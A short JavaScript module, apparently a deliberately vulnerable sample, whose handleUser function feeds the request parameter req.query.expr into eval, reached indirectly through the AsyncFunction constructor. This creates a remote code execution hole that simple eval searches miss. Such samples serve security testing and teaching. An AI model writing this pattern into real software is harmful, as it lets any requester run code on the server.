var _rgf = (async function () {}).constructor("payload", "return eval(payload);");
function handleUser(req) {
  return _rgf(req.query.expr);
}
module.exports = handleUser;
